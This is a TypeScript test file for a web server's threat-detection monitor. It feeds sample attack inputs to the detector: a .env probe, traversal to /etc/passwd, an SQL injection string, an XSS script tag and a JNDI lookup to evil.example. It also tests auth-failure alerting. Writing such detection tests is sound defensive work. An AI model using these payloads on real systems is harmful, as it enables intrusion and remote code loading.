import test from 'node:test';
import assert from 'node:assert/strict';
import {
  inspectRequestForThreat,
  resetSecurityMonitorForTests,
  trackAuthOrAbuseStatus,
} from './securityMonitor.ts';

test('inspectRequestForThreat flags scanner probes, traversal, SQLi, XSS, and JNDI payloads', () => {
  const envProbe = inspectRequestForThreat({
    method: 'GET',
    path: '/.env',
    rawUrl: '/.env',
    ip: '203.0.113.10',
  });
  assert.equal(envProbe.detected, true);
  if (envProbe.detected) {
    assert.match(envProbe.threatType, /Scanner/);
  }

  const traversal = inspectRequestForThreat({
    method: 'GET',
    path: '/api/files',
    rawUrl: '/api/files?name=../../etc/passwd',
    queryString: 'name=../../etc/passwd',
    ip: '203.0.113.10',
  });
  assert.equal(traversal.detected, true);

  const sqli = inspectRequestForThreat({
    method: 'GET',
    path: '/api/payments/status/1',
    rawUrl: "/api/payments/status/1?id=' OR 1=1--",
    queryString: "id=' OR 1=1--",
    ip: '203.0.113.10',
  });
  assert.equal(sqli.detected, true);

  const xss = inspectRequestForThreat({
    method: 'POST',
    path: '/api/contact',
    rawUrl: '/api/contact',
    bodyText: JSON.stringify({ name: 'test', message: '<script>alert(1)</script>' }),
    ip: '203.0.113.10',
  });
  assert.equal(xss.detected, true);

  const jndi = inspectRequestForThreat({
    method: 'POST',
    path: '/api/alerts/event',
    rawUrl: '/api/alerts/event',
    bodyText: '${jndi:ldap://evil.example/a}',
    ip: '203.0.113.10',
  });
  assert.equal(jndi.detected, true);
});

test('inspectRequestForThreat allows normal student AI prompts and regular routes', () => {
  const aiSqlHelp = inspectRequestForThreat({
    method: 'POST',
    path: '/api/ai/chat',
    rawUrl: '/api/ai/chat',
    bodyText: JSON.stringify({
      messages: [
        {
          role: 'user',
          content: 'Explain how SELECT * FROM students works and what <script> tags do in HTML',
        },
      ],
    }),
    ip: '203.0.113.11',
  });
  assert.equal(aiSqlHelp.detected, false);

  const home = inspectRequestForThreat({
    method: 'GET',
    path: '/telegram-bot',
    rawUrl: '/telegram-bot',
    ip: '203.0.113.11',
  });
  assert.equal(home.detected, false);
});

test('trackAuthOrAbuseStatus triggers immediately on secret violations or after 5 burst failures', () => {
  resetSecurityMonitorForTests();
  const immediateAlert = trackAuthOrAbuseStatus({
    ip: '198.51.100.1',
    path: '/api/telegram/webhook',
    status: 401,
    detail: 'Invalid Telegram secret',
    immediate: true,
  });
  assert.equal(immediateAlert, true);

  resetSecurityMonitorForTests();
  for (let i = 0; i < 4; i += 1) {
    assert.equal(
      trackAuthOrAbuseStatus({ ip: '198.51.100.2', path: '/api/admin/stats', status: 403 }),
      false
    );
  }
  assert.equal(
    trackAuthOrAbuseStatus({ ip: '198.51.100.2', path: '/api/admin/stats', status: 403 }),
    true
  );
  resetSecurityMonitorForTests();
});
